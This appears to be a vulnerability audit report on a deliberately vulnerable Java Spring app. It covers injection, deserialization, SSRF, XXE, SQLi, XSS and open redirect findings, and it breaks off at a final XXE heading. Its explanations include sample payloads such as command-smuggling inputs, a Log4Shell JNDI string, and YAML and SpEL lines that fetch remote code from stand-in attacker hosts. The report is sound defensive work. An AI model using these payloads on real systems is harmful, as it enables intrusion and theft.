
## src/main/java/org/joychou/RMI/Server.java

### [HIGH] Java RMI endpoint vulnerable to unsafe deserialization of untrusted remote data
- **File**: `src/main/java/org/joychou/RMI/Server.java:19-22`
- **CWE**: CWE-502
- **Evidence**:
```java
Hello stub = (Hello) UnicastRemoteObject.exportObject(obj, 0);
LocateRegistry.createRegistry(1099);
Registry registry = LocateRegistry.getRegistry();
registry.bind("Hello", stub);
```
- **Explanation**: The code starts a standard Java RMI server on port 1099 with no authentication, no TLS, and no deserialization filtering (no `ObjectInputFilter`/`sun.rmi.runtime` restrictions are configured). Any client that can reach port 1099 can send arbitrary serialized Java objects to the registry and the exported remote object. During RMI invocation, the server deserializes attacker-controlled data, so an attacker can use a crafted gadget-chain payload (e.g., ysoserial JRMP/Registry exploits) to achieve remote code execution if a vulnerable gadget library is on the server classpath. Additionally, the registry binds on all interfaces without any access control, allowing unauthenticated remote attackers to interact with it.

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] OS Command Injection via `filepath` parameter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
ProcessBuilder builder = new ProcessBuilder(cmdList);
```
- **Explanation**: The unvalidated user-supplied `filepath` parameter is concatenated into a string executed by `sh -c`. An attacker can request `/codeinject?filepath=/tmp;cat /etc/passwd` (or use backticks/`$()`) to execute arbitrary commands on the server. The command output is even returned in the HTTP response, giving direct feedback. Impact: full remote code execution.

### [CRITICAL] OS Command Injection via `Host` header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Evidence**:
```
String host = request.getHeader("host");
...
String[] cmdList = new String[]{"sh", "-c", "curl " + host};
```
- **Explanation**: The attacker-controlled `Host` request header is concatenated into a command executed via `sh -c`. Sending `Host: hacked by joychou;cat /etc/passwd` (or `Host: x$(id)`) executes arbitrary commands. Impact: full remote code execution via a trivially forgeable HTTP header.

### [MEDIUM] Command injection relying on blacklist filter (incomplete mitigation)
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:57`
- **CWE**: CWE-78
- **Evidence**:
```
String filterFilePath = SecurityUtil.cmdFilter(filepath);
...
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filterFilePath};
```
- **Explanation**: User input is still passed to `sh -c` with only a blacklist-style filter (`SecurityUtil.cmdFilter`). Blacklist filtering for shell metacharacters is notoriously bypassable (e.g., encodings, shell expansions, characters the filter misses), leaving a likely command injection path. The proper fix is to not invoke a shell or strictly whitelist input (e.g., `[A-Za-z0-9._/-]+`).

## src/main/java/org/joychou/controller/Cors.java

### [HIGH] CORS misconfiguration — Origin reflected with credentials allowed
- **File**: `src/main/java/org/joychou/controller/Cors.java:26-31`
- **CWE**: CWE-942 (and CWE-346)
- **Evidence**:
```java
@GetMapping("/vuln/origin")
public String vuls1(HttpServletRequest request, HttpServletResponse response) {
    String origin = request.getHeader("origin");
    response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
    response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
    return info;
}
```
- **Explanation**: The endpoint reflects the attacker-controlled `Origin` header verbatim into `Access-Control-Allow-Origin` while simultaneously enabling `Access-Control-Allow-Credentials: true`. Any origin is therefore allowed to read the response with the victim's cookies attached. An attacker hosting a malicious page can run `fetch("https://victim.example/cors/vuln/origin", {credentials: "include"})` and read the returned JSON (which contains personal info such as name and phone number) cross-origin, defeating the same-origin policy for any logged-in victim.

### [LOW] Wildcard CORS on sensitive data endpoint without credentials check
- **File**: `src/main/java/org/joychou/controller/Cors.java:33-38`
- **CWE**: CWE-942
- **Evidence**:
```java
@GetMapping("/vuln/setHeader")
public String vuls2(HttpServletResponse response) {
    response.setHeader("Access-Control-Allow-Origin", "*");
    return info;
}
```
- **Explanation**: The endpoint returns user PII and sets `Access-Control-Allow-Origin: *`, allowing any website's JavaScript to read the response. Because credentials are not enabled the impact is limited to data readable without cookie-authenticated context, but if the route were ever placed behind cookie/session auth the wildcard would expose it to any origin.

## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Unsafe Java deserialization of attacker-controlled cookie leads to RCE
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:46-50`
- **CWE**: CWE-502
- **Evidence**:
```
byte[] decoded = Base64.getDecoder().decode(rememberMe);

ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
ObjectInputStream in = new ObjectInputStream(bytes);
in.readObject();
```
- **Explanation**: The value of the `rememberMe` cookie is fully attacker-controlled and is Base64-decoded and passed directly to native Java deserialization with no class filtering. Using a gadget chain available on the classpath (e.g., ysoserial `CommonsCollections5`, as noted in the code's own comment) an attacker achieves unauthenticated remote code execution on the server.

### [CRITICAL] Jackson polymorphic deserialization via `enableDefaultTyping` leads to RCE
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:89-94`
- **CWE**: CWE-502
- **Evidence**:
```
public void Jackson(String payload) {
    ObjectMapper mapper = new ObjectMapper();
    mapper.enableDefaultTyping();
    ...
    Object obj = mapper.readValue(payload, Object.class);
```
- **Explanation**: The `payload` request parameter is deserialized by Jackson with `enableDefaultTyping()`, which allows the JSON to instantiate arbitrary classes (`["class.name", {...}]`). Combined with gadget classes on the classpath (e.g., `JndiRealmFactory` triggering JNDI/LDAP injection, as shown in the commented payload), this yields unauthenticated RCE.

### [LOW] Incomplete deserialization hardening: blacklist-based class check
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:76-77`
- **CWE**: CWE-502
- **Evidence**:
```
AntObjectInputStream in = new AntObjectInputStream(bytes);  // throw InvalidClassException
in.readObject();
```
- **Explanation**: The "security" endpoint still deserializes attacker-supplied data, relying on a blacklist (`AntObjectInputStream`). Blacklist filtering is bypassable with gadget chains not on the list, so attacker-controlled cookie data still reaches `readObject()` and may allow RCE depending on the blacklist's completeness. A whitelist of expected classes should be used instead.

## src/main/java/org/joychou/controller/Fastjson.java

### [CRITICAL] Fastjson deserialization of untrusted JSON allows remote code execution
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502
- **Evidence**:
```
JSONObject ob = JSON.parseObject(params);
```
- **Explanation**: The endpoint parses attacker-controlled POST body with `JSON.parseObject` without disabling autoType. Depending on the bundled fastjson version, an attacker can send a `{"@type": "..."}` payload (e.g., the `TemplatesImpl` gadget shown at line 32, or JNDI-based gadgets like `JdbcRowSetImpl`) to achieve arbitrary code execution or SSRF via JNDI lookup. Even without `Feature.SupportNonPublicField` enabled, many autoType gadgets (JNDI injection, file write) remain exploitable in vulnerable fastjson versions (<1.2.83 without safeMode). The hardcoded gadget in `main` confirms the intended exploitable gadget chain exists on the classpath. Impact: full remote code execution as the application user.

## src/main/java/org/joychou/controller/FileUpload.java

### [HIGH] Path traversal in file upload via attacker-controlled original filename
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62` (also line 92/144)
- **CWE**: CWE-22
- **Evidence**:
```
Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: `file.getOriginalFilename()` is derived from the client-supplied multipart `filename` header and is concatenated directly to the upload directory without normalization or basename extraction. An attacker can send a filename such as `../../../etc/cron.d/evil` (or `../../webapps/ROOT/shell.jsp`) to write arbitrary files outside `/tmp/`, at an attacker-chosen path, with arbitrary content. This can lead to remote code execution (e.g., writing into web root, cron directories, SSH authorized_keys). The same flaw exists in `uploadPicture` (line 144), so even the "picture-only" endpoint allows writing an image-content file to an arbitrary path, and the suffix check can be satisfied with `shell.jsp?.jpg`-style traversal names depending on the trailing component. Impact: arbitrary file write → potential RCE.

### [MEDIUM] Upload validation relies on client-controlled Content-Type (MIME blacklist bypass)
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:91,113-128`
- **CWE**: CWE-434
- **Evidence**:
```
String mimeType = multifile.getContentType(); // 获取MIME类型
...
if (SecurityUtil.replaceSpecialStr(mimeType).toLowerCase().contains(blackMimeType)) {
```
- **Explanation**: The MIME type is taken from the HTTP request and is fully attacker-controlled; the blacklist (text/html, javascript, xml…) can be bypassed simply by sending a different Content-Type such as `image/jpeg` while the file content is HTML or any other payload (the file content check only requires the magic bytes parse as an image, which polyglot files satisfy). A polyglot GIF/HTML file can be stored server-side and later served with HTML content-type sniffing, enabling stored XSS depending on how `/tmp/` uploads are exposed. Severity is tempered because the image-magic-byte check blocks plain HTML, but the blacklist approach is inherently bypassable.

## src/main/java/org/joychou/controller/Jwt.java

### [LOW] Session JWT cookie missing HttpOnly flag
- **File**: `src/main/java/org/joychou/controller/Jwt.java:40-45`
- **CWE**: CWE-1004
- **Evidence**:
```
Cookie cookie = new Cookie(COOKIE_NAME, token);

cookie.setMaxAge(86400);    // 1 DAY
cookie.setPath("/");
cookie.setSecure(true);
response.addCookie(cookie);
```
- **Explanation**: The JWT token issued as the authentication credential is set with `Secure` but without `HttpOnly`. Any XSS in the application (or a compromised third-party script) can read `document.cookie` and exfiltrate the JWT, allowing the attacker to hijack the user's session for up to 1 day, even if the XSS itself is later fixed. Fix by adding `cookie.setHttpOnly(true)` (and preferably `SameSite`).

## src/main/java/org/joychou/controller/Log4j.java

### [CRITICAL] Log4j JNDI lookup injection (Log4Shell / RCE)
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-917 (also CWE-74)
- **Evidence**:
```
@RequestMapping(value = "/log4j")
public String log4j(String token) {
    logger.error(token);
```
- **Explanation**: The attacker-controlled `token` request parameter is passed directly to Log4j2 `logger.error()`. If a vulnerable Log4j2 version (< 2.15.0, and before 2.17.0 depending on mitigations) is on the classpath, a request such as `/log4j?token=${jndi:ldap://attacker.com/exploit}` causes Log4j to perform a JNDI lookup, fetching and loading a remote LDAP/RMI resource and executing attacker-supplied code — unauthenticated remote code execution. Even when the application's logging level is configured above ERROR, `logger.error` is used here, so the lookup is triggered. Impact: full server compromise. Fix: upgrade Log4j to ≥ 2.17.1, or remove/neutralize the user-supplied input before logging.

## src/main/java/org/joychou/controller/PathTraversal.java

### [HIGH] Path Traversal in file read endpoint
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:25-27`
- **CWE**: CWE-22
- **Evidence**:
```
@GetMapping("/path_traversal/vul")
public String getImage(String filepath) throws IOException {
    return getImgBase64(filepath);
}
...
File f = new File(imgFile);
if (f.exists() && !f.isDirectory()) {
    byte[] data = Files.readAllBytes(Paths.get(imgFile));
```
- **Explanation**: The user-supplied `filepath` parameter is passed directly to file reading with no validation or canonicalization. An attacker can supply `../../../../../etc/passwd` (or an absolute path like `/etc/passwd` on Unix or `C:\Windows\win.ini` on Windows) to read arbitrary files readable by the application. The file contents are returned base64-encoded in the HTTP response, giving direct arbitrary file disclosure, including source code, configuration files, and secrets. The `/path_traversal/sec` endpoint is protected by `SecurityUtil.pathFilter`, but the `/vul` endpoint has no such check.

## src/main/java/org/joychou/controller/QLExpress.java

### [CRITICAL] Remote Code Execution via QLExpress expression injection
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:22-26`
- **CWE**: CWE-94 (Improper Control of Generation of Code)
- **Evidence**:
```java
String express = WebUtils.getRequestBody(req);
System.out.println(express);
ExpressRunner runner = new ExpressRunner();
DefaultContext<String, Object> context = new DefaultContext<String, Object>();
Object r = runner.execute(express, context, null, true, false);
```
- **Explanation**: The attacker-controlled raw request body is passed directly to `ExpressRunner.execute()` without any sandboxing or security strategy. QLExpress allows full Java API access from expressions, so an attacker can load and instantiate arbitrary remote classes via `URLClassLoader` (as shown in the comment in the code itself) to achieve unauthenticated remote code execution on the server. The endpoint is mapped to `/qlexpress/vuln1` with no authentication or input validation, so any client able to reach the application gets RCE. The `/sec` endpoint does not appear vulnerable: it enables `setForbidInvokeSecurityRiskMethods(true)` and whitelists only `String#length`, which mitigates arbitrary method invocation.

## src/main/java/org/joychou/controller/Rce.java

### [CRITICAL] OS Command Injection via Runtime.exec
- **File**: `src/main/java/org/joychou/controller/Rce.java:36`
- **CWE**: CWE-78
- **Evidence**:
```
public String CommandExec(String cmd) {
    ...
    Process p = run.exec(cmd);
```
- **Explanation**: The `cmd` request parameter is passed directly to `Runtime.exec`, allowing an attacker to execute arbitrary OS commands (e.g. `GET /rce/runtime/exec?cmd=whoami`), leading to full server compromise.

### [CRITICAL] OS Command Injection via ProcessBuilder
- **File**: `src/main/java/org/joychou/controller/Rce.java:68`
- **CWE**: CWE-78
- **Evidence**:
```
String[] arrCmd = {"/bin/sh", "-c", cmd};
ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
```
- **Explanation**: User-supplied `cmd` is passed as the shell command to `/bin/sh -c`, allowing arbitrary command execution with the privileges of the application.

### [CRITICAL] Remote Code Execution via ScriptEngine loading attacker-controlled URL
- **File**: `src/main/java/org/joychou/controller/Rce.java:99-100`
- **CWE**: CWE-94
- **Evidence**:
```
String cmd = String.format("load(\"%s\")", jsurl);
engine.eval(cmd, bindings);
```
- **Explanation**: The `jsurl` parameter is interpolated into a `load(...)` Nashorn call and evaluated. An attacker hosts a malicious JS file that invokes `java.lang.Runtime.getRuntime().exec(...)`, achieving remote code execution (also potential SSRF via the URL fetch).

### [CRITICAL] Unsafe YAML Deserialization Leading to RCE
- **File**: `src/main/java/org/joychou/controller/Rce.java:112-113`
- **CWE**: CWE-502
- **Evidence**:
```
Yaml y = new Yaml();
y.load(content);
```
- **Explanation**: SnakeYAML's default constructor allows instantiating arbitrary classes via global tags. An attacker supplies `!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://attacker/yaml-payload.jar"]]]]` to load a malicious JAR and execute arbitrary code.

### [CRITICAL] Arbitrary Code Execution via GroovyShell
- **File**: `src/main/java/org/joychou/controller/Rce.java:128-129`
- **CWE**: CWE-94
- **Evidence**:
```
GroovyShell groovyShell = new GroovyShell();
groovyShell.evaluate(content);
```
- **Explanation**: The `content` request parameter is evaluated as Groovy code, allowing an attacker to execute arbitrary code (e.g. `"whoami".execute()` or shell via `Execute`) with application privileges.

## src/main/java/org/joychou/controller/SQLI.java

### [CRITICAL] SQL Injection via string concatenation in JDBC Statement
- **File**: `src/main/java/org/joychou/controller/SQLI.java:65`
- **CWE**: CWE-89
- **Evidence**:
```
String sql = "select * from users where username = '" + username + "'";
ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: The `username` request parameter is concatenated directly into the SQL query and executed with `Statement`. An attacker can send `?username=' or '1'='1` (or a `UNION SELECT` payload) to bypass the WHERE clause and dump arbitrary table data, including password hashes.

### [CRITICAL] SQL Injection despite PreparedStatement (concatenation before prepare)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149`
- **CWE**: CWE-89
- **Evidence**:
```
String sql = "select * from users where username = '" + username + "'";
PreparedStatement st = con.prepareStatement(sql);
```
- **Explanation**: Using `PreparedStatement` does not help because the user input is concatenated into the SQL string before it is prepared. The same `?username=joychou' or 'a'='a` payload yields authentication bypass / full data disclosure.

### [HIGH] SQL Injection via MyBatis `${}` mapper (vuln01)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:183`
- **CWE**: CWE-89
- **Evidence**:
```
return userMapper.findByUserNameVuln01(username);
```
- **Explanation**: Per the documented generated query, the mapper interpolates the raw parameter (`${username}`), so `?username=joychou' or '1'='1` breaks out of the string literal, allowing arbitrary SQL execution and data exfiltration.

### [HIGH] SQL Injection via MyBatis LIKE interpolation (vuln02)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:193`
- **CWE**: CWE-89
- **Evidence**:
```
return userMapper.findByUserNameVuln02(username);
```
- **Explanation**: The value is embedded raw into a `LIKE '%...'` clause (string interpolation), so a payload such as `?username=%' or '1'='1` alters the query logic and permits injection/data disclosure.

### [HIGH] SQL Injection in ORDER BY clause (vuln03)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:203`
- **CWE**: CWE-89
- **Evidence**:
```
return userMapper.findByUserNameVuln03(sort);
```
- **Explanation**: The `sort` parameter is interpolated directly into `ORDER BY` (documented as `order by id desc--`), where placeholders cannot be parameterized. An attacker can inject arbitrary SQL after `ORDER BY` (e.g., `?sort=id desc; --` or time-based/boolean payloads) to extract data from the database.

## src/main/java/org/joychou/controller/SSRF.java

### [CRITICAL] SSRF via user-controlled URL in `/ssrf/urlConnection/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:44-47`
- **CWE**: CWE-918
- **Evidence**:
```java
@RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
public String URLConnectionVuln(String url) {
    return HttpUtils.URLConnection(url);
}
```
- **Explanation**: The attacker-supplied `url` is fetched server-side with no validation. Follows redirects and supports `file`, `ftp`, `jar` protocols (per the code's own comment), so an attacker can read local files (`file:///etc/passwd`), scan internal networks, and hit internal services (e.g., cloud metadata at `http://169.254.169.254`).

### [CRITICAL] SSRF via user-controlled URL in `/ssrf/HttpURLConnection/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:87-90`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/HttpURLConnection/vuln")
public String httpURLConnectionVuln(@RequestParam String url) {
    return HttpUtils.HttpURLConnection(url);
}
```
- **Explanation**: No SSRF check; response body is returned to the attacker, enabling full-read SSRF against internal hosts and metadata services.

### [CRITICAL] SSRF via `URL.openStream()` in `/ssrf/openStream` (arbitrary protocol/file read)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:118-134`
- **CWE**: CWE-918
- **Evidence**:
```java
URL u = new URL(url);
...
inputStream = u.openStream(); // send request
outputStream = response.getOutputStream();
while ((length = inputStream.read(bytes)) > 0) {
    outputStream.write(bytes, 0, length);
}
```
- **Explanation**: No protocol or host validation. `file://`, `jar://`, `ftp://`, `http://` all work; the fetched content is streamed back in the HTTP response, giving an attacker direct local file read and internal network access. The `content-disposition` filename is also derived from attacker input (header content injection is possible via CRLF in the URL-derived name).

### [HIGH] SSRF via `HttpAsyncClients` in `/ssrf/HttpSyncClients/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:265-268`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/HttpSyncClients/vuln")
public String HttpSyncClients(@RequestParam("url") String url) {
    return HttpUtils.HttpAsyncClients(url);
}
```
- **Explanation**: Unvalidated URL fetched server-side with redirects followed and the response returned, allowing internal host enumeration and interaction with internal-only services.

### [HIGH] SSRF via `RestTemplate` in `/ssrf/restTemplate/vuln2`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:285-290`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/restTemplate/vuln2")
public String RestTemplateUrl(String url){
    ...
    return httpService.RequestHttp(url, headers);
}
```
- **Explanation**: User-controlled URL fetched with no SSRF validation (unlike vuln1, redirects are not banned), enabling requests to arbitrary internal endpoints with full response disclosure.

### [HIGH] SSRF via Hutool `HttpUtil.get` in `/ssrf/hutool/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:298-301`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/hutool/vuln")
public String hutoolHttp(String url){
    return HttpUtil.get(url);
}
```
- **Explanation**: Unvalidated URL fetched and its body returned to the attacker; exploitable for internal service access and cloud metadata credential theft.

### [MEDIUM] DNS rebinding bypass in `/ssrf/dnsrebind/vuln` (TOCTOU between check and fetch)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:308-315`
- **CWE**: CWE-918 (SSRF filter bypass via DNS rebinding, CWE-367-adjacent)
- **Evidence**:
```java
java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
    return "Dangerous url";
}
return HttpUtil.get(url);
```
- **Explanation**: The URL's hostname is resolved during `checkSSRFWithoutRedirect` and then resolved again independently by `HttpUtil.get`. The code itself disables DNS caching (`ttl 0`), so an attacker using a DNS name that alternates between a public IP (passing the check) and an internal IP (at fetch time) bypasses the blacklist and reaches internal services.

## src/main/java/org/joychou/controller/SSTI.java

### [CRITICAL] Server-Side Template Injection (SSTI) leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/SSTI.java:37`
- **CWE**: CWE-1336
- **Evidence**:
```java
@GetMapping("/velocity")
public void velocity(String template) {
    Velocity.init();
    VelocityContext context = new VelocityContext();
    StringWriter swOut = new StringWriter();
    Velocity.evaluate(context, swOut, "test", template);
}
```
- **Explanation**: The user-supplied `template` request parameter is passed directly to `Velocity.evaluate()`, which evaluates it as a Velocity template. An attacker can inject Velocity directives and reflective calls (e.g. `#set($e="e");$e.getClass().forName("java.lang.Runtime")...`) to execute arbitrary operating-system commands on the server, resulting in full remote code execution and system compromise.

## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] SpEL Expression Injection via HTTP Parameter
- **File**: `src/main/java/org/joychou/controller/SpEL.java:25-27`
- **CWE**: CWE-917 (Expression Language Injection)
- **Evidence**:
```
@RequestMapping("/spel/vuln1")
public String spel_vuln1(String value) {
    ExpressionParser parser = new SpelExpressionParser();
    return parser.parseExpression(value).getValue().toString();
}
```
- **Explanation**: The unauthenticated request parameter `value` is parsed and evaluated as a SpEL expression using `SpelExpressionParser` with the default `StandardEvaluationContext`, which allows type references and method invocation. An attacker sends e.g. `?value=T(java.lang.Runtime).getRuntime().exec("curl http://evil/shell")` to execute arbitrary operating-system commands on the server, leading to full remote code execution. Even the `exec(String[])` restriction on newer JDKs doesn't prevent spawning a process via `exec(cmdarray)` or other gadget chains (e.g., `T(java.lang.ProcessBuilder)`).

### [CRITICAL] SpEL Template Expression Injection via HTTP Parameter
- **File**: `src/main/java/org/joychou/controller/SpEL.java:36-41`
- **CWE**: CWE-917 (Expression Language Injection)
- **Evidence**:
```
StandardEvaluationContext context = new StandardEvaluationContext();
SpelExpressionParser parser = new SpelExpressionParser();
Expression expression = parser.parseExpression(value, new TemplateParserContext());
Object x = expression.getValue(context);    // trigger vulnerability point
```
- **Explanation**: The attacker-supplied `value` is parsed with `TemplateParserContext`, so any `#{...}` block in the request is evaluated as SpEL against a `StandardEvaluationContext` (full privileges: type references, constructors, method calls). A request like `?value=#{T(java.lang.Runtime).getRuntime().exec('calc')}` yields arbitrary command execution / RCE without authentication. Fix like `spel_sec` by using `SimpleEvaluationContext` (or better, never evaluate user input).

## src/main/java/org/joychou/controller/URLRedirect.java

### [HIGH] Open Redirect in `/urlRedirect/redirect`
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:32-34`
- **CWE**: CWE-601
- **Evidence**:
```
@GetMapping("/redirect")
public String redirect(@RequestParam("url") String url) {
    return "redirect:" + url;
}
```
- **Explanation**: The user-supplied `url` parameter is concatenated directly into a Spring `redirect:` view, which sets the `Location` header. An attacker can craft `https://victim.com/urlRedirect/redirect?url=https://evil.com` to redirect users to a phishing/malware site while appearing to originate from the trusted domain. No whitelist validation is applied.

### [HIGH] Open Redirect via Location Header in `/urlRedirect/setHeader`
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:42-46`
- **CWE**: CWE-601
- **Evidence**:
```
String url = request.getParameter("url");
response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
response.setHeader("Location", url);
```
- **Explanation**: The `Location` header is set to fully attacker-controlled input without validation. An attacker can redirect users to any external site (e.g., `?url=https://evil.com`). Because the status is 301 (permanently moved), browsers/proxies may cache the redirect, amplifying the impact of a phished link.

### [HIGH] Open Redirect in `/urlRedirect/sendRedirect`
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:54-56`
- **CWE**: CWE-601
- **Evidence**:
```
String url = request.getParameter("url");
response.sendRedirect(url); // 302 redirect
```
- **Explanation**: `sendRedirect` is called with unvalidated user input, allowing an attacker to redirect users to arbitrary external URLs (e.g., `?url=https://evil.com`). This enables phishing campaigns that leverage the trusted application's domain in links (IM, email), and may bypass URL-based security filters that trust the legitimate domain.

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected XSS via unescaped user input
- **File**: `src/main/java/org/joychou/controller/XSS.java:29`
- **CWE**: CWE-79
- **Evidence**:
```
public static String reflect(String xss) {
    return xss;
}
```
- **Explanation**: The `xss` request parameter is returned verbatim in the response body (`@ResponseBody` returning `text/html`), so an attacker can inject arbitrary JavaScript via a crafted URL like `/xss/reflect?xss=<script>alert(1)</script>`, executing script in the victim's browser (session theft, defacement, phishing).

### [HIGH] Stored (cookie-based) XSS via unescaped cookie value
- **File**: `src/main/java/org/joychou/controller/XSS.java:57`
- **CWE**: CWE-79
- **Evidence**:
```
public String show(@CookieValue("xss") String xss) {
    return xss;
}
```
- **Explanation**: The `xss` cookie set by `/xss/stored/store` (line 43–44, no validation or encoding) is returned unescaped in the HTML response. An attacker who can set the victim's cookie value (e.g., via a subdomain, MITM, or the store endpoint itself) injects persistent script that executes whenever the victim visits `/xss/stored/show`.

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] Insecure XStream deserialization (RCE)
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:28`
- **CWE**: CWE-502
- **Evidence**:
```java
XStream xstream = new XStream(new DomDriver());
xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
xstream.fromXML(xml);
```
- **Explanation**: The endpoint deserializes attacker-controlled XML with `AnyTypePermission.ANY`, allowing arbitrary type instantiation. An attacker POSTs a crafted XML payload (e.g., dynamic proxy/gadget chains like `EventHandler`, `ProcessBuilder`-based chains) to `/xstream` with `Content-Type: application/xml`, achieving remote code execution on the server, regardless of XStream version since the security framework is explicitly disabled.

## src/main/java/org/joychou/controller/XXE.java

### [HIGH] XXE in XMLReader via user-supplied body
- **File**: `src/main/java/org/joychou/controller/XXE.java:53-54`
- **CWE**: CWE-611
- **Evidence**:
```
XMLReader xmlReader = XMLReaderFactory.createXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: `XMLReaderFactory.createXMLReader()` has external entities enabled by default. An attacker POSTs XML with a DOCTYPE defining an external entity (`file:///etc/passwd` or `http://attacker/`), causing local file disclosure or SSRF. No DTD hardening features are set.

### [HIGH] XXE in SAXBuilder (JDOM2)
- **File**: `src/main/java/org/joychou/controller/XXE.java:92-94`
- **CWE**: CWE-611
- **Evidence**:
```
SAXBuilder builder = new SAXBuilder();
builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: Default `SAXBuilder` resolves external entities from attacker-controlled POST body, enabling file read and SSRF via external entity declarations.

### [HIGH] XXE in SAXReader (dom4j)
- **File**: `src/main/java/org/joychou/controller/XXE.java:129-131`
- **CWE**: CWE-611
- **Evidence**:
```
SAXReader reader = new SAXReader();
reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: Default dom4j `SAXReader` processes external entities, allowing arbitrary file read (e.g., `<!ENTITY xxe SYSTEM "file:///etc/passwd">`) and SSRF from user input.

### [HIGH] XXE in SAXParser
- **File**: `src/main/java/org/joychou/controller/XXE.java:166-168`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser parser = spf.newSAXParser();
parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());  // parse xml
```
- **Explanation**: Factory is created without disabling external entities or DTDs; attacker-supplied XML with external entities leads to file disclosure and SSRF.

### [HIGH] XXE in Digester
- **File**: `src/main/java/org/joychou/controller/XXE.java:204-205`
- **CWE**: CWE-611
- **Evidence**:
```
Digester digester = new Digester();
digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: Commons Digester wraps an unhardened SAX parser; external entity declarations in the request body are resolved, enabling file read and SSRF.

### [HIGH] XXE in DocumentBuilder with response reflected
- **File**: `src/main/java/org/joychou/controller/XXE.java:239-255`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
InputSource is = new InputSource(request.getInputStream());
Document document = db.parse(is);  // parse xml
...
buf.append(String.format("%s: %s\n", node.getNodeName(), node.getTextContent()));
...
return buf.toString();
```
- **Explanation**: No DTD/entity hardening; entity content is expanded and returned directly in the HTTP response, making this a non-blind XXE — an attacker can exfiltrate `file:///etc/passwd` or internal URLs in a single request.

### [HIGH] XInclude injection (XXE variant)
- **File**: `src/main/java/org/joychou/controller/XXE.java:292-298`
- **CWE**: CWE-611
- **Evidence**:
```
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
DocumentBuilder db = dbf.newDocumentBuilder();
StringReader sr = new StringReader(body);
InputSource is = new InputSource(sr);
Document document = db.parse(is);  // parse xml
```
- **Explanation**: XInclude is explicitly enabled with no restrictions on the parser. Attacker-supplied `<xi:include href="file:///etc/passwd" parse="text"/>` causes arbitrary local file inclusion/SSRF during parsing.

### [HIGH] XXE in XMLReader from unhardened SAXParser
- **File**: `src/main/java/org/joychou/controller/XXE.java:348-351`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser saxParser = spf.newSAXParser();
XMLReader xmlReader = saxParser.getXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: `getXMLReader()` inherits default external entity resolution; POSTed DOCTYPE/entities are resolved → file disclosure and SSRF.

### [HIGH] XXE in DocumentHelper.parseText (dom4j)
- **File**: `src/main/java/org/joychou/controller/XXE.java:392`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentHelper.parseText(body); // parse xml
```
- **Explanation**: Vulnerable on dom4j < 2.1.1 (per the code's own comment, ENTITY is only disabled in ≥2.1.1). Unless dependency version is confirmed ≥2.1.1, external entity resolution from attacker POST body enables file read and SSRF.

### [HIGH] XXE via Spring Data XMLBeam projection (CVE-2018-1259)
